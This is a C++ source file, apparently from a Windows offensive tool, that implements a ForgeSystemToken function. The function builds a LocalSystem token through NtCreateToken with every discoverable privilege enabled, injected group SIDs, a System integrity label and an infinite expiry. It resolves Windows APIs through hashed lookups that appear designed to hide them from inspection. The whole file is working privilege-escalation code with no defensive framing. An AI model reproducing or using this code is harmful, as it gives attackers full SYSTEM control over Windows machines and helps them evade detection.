#include "pch.h"
#include "token_forge.h"
#include "nt_defs.h"
#include "token_utils.h"
#include <vector>
#include <iostream>

#include "api_resolver.h"

#define MAX_PRIV_COUNT 45

namespace {

bool IsIntegrityGroup(const SID_AND_ATTRIBUTES& group) {
    return group.Sid != nullptr &&
        (((group.Attributes & SE_GROUP_INTEGRITY) != 0) ||
         IsMandatoryLabelSid(group.Sid));
}

PTOKEN_GROUPS BuildTokenGroups(
    PTOKEN_GROUPS originalGroups,
    const std::vector<PSID>& serviceSids,
    PSID systemIntegritySid,
    std::vector<BYTE>& storage) {
    if (originalGroups == nullptr || systemIntegritySid == nullptr) {
        return nullptr;
    }

    DWORD retainedGroupCount = 0;
    for (DWORD i = 0; i < originalGroups->GroupCount; i++) {
        if (!IsIntegrityGroup(originalGroups->Groups[i])) {
            ++retainedGroupCount;
        }
    }

    const DWORD groupCount =
        retainedGroupCount +
        static_cast<DWORD>(serviceSids.size()) +
        1;
    const size_t bufferSize =
        sizeof(TOKEN_GROUPS) +
        (groupCount * sizeof(SID_AND_ATTRIBUTES)) +
        0x1000;

    storage.assign(bufferSize, 0);
    PTOKEN_GROUPS newGroups =
        reinterpret_cast<PTOKEN_GROUPS>(storage.data());

    DWORD groupIndex = 0;
    for (DWORD i = 0; i < originalGroups->GroupCount; i++) {
        if (IsIntegrityGroup(originalGroups->Groups[i])) {
            continue;
        }

        newGroups->Groups[groupIndex] = originalGroups->Groups[i];
        ++groupIndex;
    }

    constexpr DWORD kServiceGroupAttributes =
        SE_GROUP_ENABLED |
        SE_GROUP_ENABLED_BY_DEFAULT |
        SE_GROUP_OWNER;
    for (PSID serviceSid : serviceSids) {
        newGroups->Groups[groupIndex].Sid = serviceSid;
        newGroups->Groups[groupIndex].Attributes =
            kServiceGroupAttributes;
        ++groupIndex;
    }

    newGroups->Groups[groupIndex].Sid = systemIntegritySid;
    newGroups->Groups[groupIndex].Attributes =
        SE_GROUP_INTEGRITY | SE_GROUP_INTEGRITY_ENABLED;
    ++groupIndex;
    newGroups->GroupCount = groupIndex;

    return newGroups;
}

}  // namespace

HANDLE ForgeSystemToken(
    HANDLE hSourceToken,
    const std::vector<PSID>& sidsToInject,
    PSID systemIntegritySid) {
    if (!IsSystemIntegritySid(systemIntegritySid)) {
        return NULL;
    }

    const auto ntCreateToken =
        rpc::api::Resolve<PNT_CREATE_TOKEN>(rpc::api::H_NtCreateToken);
    const auto lookupPrivilegeNameW =
        rpc::api::Resolve<decltype(&LookupPrivilegeNameW)>(
            rpc::api::H_LookupPrivilegeNameW);
    const auto allocateAndInitializeSid =
        rpc::api::Resolve<decltype(&AllocateAndInitializeSid)>(
            rpc::api::H_AllocateAndInitializeSid);
    const auto freeSid =
        rpc::api::Resolve<decltype(&FreeSid)>(rpc::api::H_FreeSid);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);

    if (ntCreateToken == nullptr ||
        lookupPrivilegeNameW == nullptr ||
        allocateAndInitializeSid == nullptr ||
        freeSid == nullptr ||
        closeHandle == nullptr) {
        return NULL;
    }

    std::vector<BYTE> bufStats, bufSource, bufUser, bufGroups, bufPrivs, bufOwner, bufPrimary, bufDacl;

    if (!GetTokenInfo(hSourceToken, TokenStatistics, bufStats) ||
        !GetTokenInfo(hSourceToken, TokenSource, bufSource) ||
        !GetTokenInfo(hSourceToken, TokenUser, bufUser) ||
        !GetTokenInfo(hSourceToken, TokenGroups, bufGroups) ||
        !GetTokenInfo(hSourceToken, TokenPrivileges, bufPrivs) ||
        !GetTokenInfo(hSourceToken, TokenOwner, bufOwner) ||
        !GetTokenInfo(hSourceToken, TokenPrimaryGroup, bufPrimary) ||
        !GetTokenInfo(hSourceToken, TokenDefaultDacl, bufDacl)) {
        return NULL;
    }

    PTOKEN_GROUPS pOriginalGroups = (PTOKEN_GROUPS)bufGroups.data();
    PTOKEN_DEFAULT_DACL pDefaultDacl = (PTOKEN_DEFAULT_DACL)bufDacl.data();
    PTOKEN_SOURCE pSource = (PTOKEN_SOURCE)bufSource.data();

    std::vector<BYTE> newGroupsBuffer;
    PTOKEN_GROUPS pNewGroups = BuildTokenGroups(
        pOriginalGroups,
        sidsToInject,
        systemIntegritySid,
        newGroupsBuffer);
    if (pNewGroups == nullptr) {
        return NULL;
    }

    SECURITY_QUALITY_OF_SERVICE sqos = {
            sizeof(sqos),
            SecurityImpersonation,
            SECURITY_DYNAMIC_TRACKING,
            FALSE };
    OBJECT_ATTRIBUTES oa = {
            sizeof(oa),
            0,
            0,
            0,
            0,
            &sqos };

    HANDLE hNewToken = NULL;
    LUID authId = SYSTEM_LUID;
    LARGE_INTEGER expTime = { 0xFFFFFFFF, 0x7FFFFFFF }; // Infinite

    std::vector<BYTE> fullPrivsBuffer(
        sizeof(TOKEN_PRIVILEGES) + (MAX_PRIV_COUNT * sizeof(LUID_AND_ATTRIBUTES)));
    PTOKEN_PRIVILEGES pFullPrivs = (PTOKEN_PRIVILEGES)fullPrivsBuffer.data();

    DWORD privCount = 0;
    for (DWORD i = 2; i < MAX_PRIV_COUNT + 2; i++) {
        LUID luid = { i, 0 };
        wchar_t name[256];
        DWORD nameLen = 256;
        if (lookupPrivilegeNameW(NULL, &luid, name, &nameLen)) {
            pFullPrivs->Privileges[privCount].Luid = luid;
            pFullPrivs->Privileges[privCount].Attributes = SE_PRIVILEGE_ENABLED | SE_PRIVILEGE_ENABLED_BY_DEFAULT;
            privCount++;
        }
    }
    pFullPrivs->PrivilegeCount = privCount;

    PSID pSystemSid = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
    allocateAndInitializeSid(
        &ntAuthority,
        1,
        SECURITY_LOCAL_SYSTEM_RID,
        0, 0, 0, 0, 0, 0, 0,
        &pSystemSid);

    TOKEN_USER systemUser = { 0 };
    systemUser.User.Sid = pSystemSid;
    systemUser.User.Attributes = 0;

    TOKEN_OWNER tokenOwner = { pSystemSid };
    TOKEN_PRIMARY_GROUP tokenPrimaryGroup = { pSystemSid };

    NTSTATUS status = ntCreateToken(
        &hNewToken,
        TOKEN_ALL_ACCESS,
        &oa,
        TokenPrimary,
        &authId,      // SYSTEM_LUID
        &expTime,
        &systemUser,  // User
        pNewGroups,   // Groups
        pFullPrivs,   // Privileges
        &tokenOwner,  // Owner
        &tokenPrimaryGroup, // PrimaryGroup
        pDefaultDacl, // DACL
        pSource
    );

    if (pSystemSid) {
        freeSid(pSystemSid);
    }

    if (status == 0 && hNewToken != NULL) {
        std::vector<BYTE> createdIntegrityBuffer;
        PSID createdIntegritySid = nullptr;
        if (GetTokenIntegritySid(
                hNewToken,
                createdIntegrityBuffer,
                &createdIntegritySid) &&
            IsSystemIntegritySid(createdIntegritySid)) {
            return hNewToken;
        }
    }

    if (hNewToken != NULL) {
        closeHandle(hNewToken);
    }
    return NULL;
}
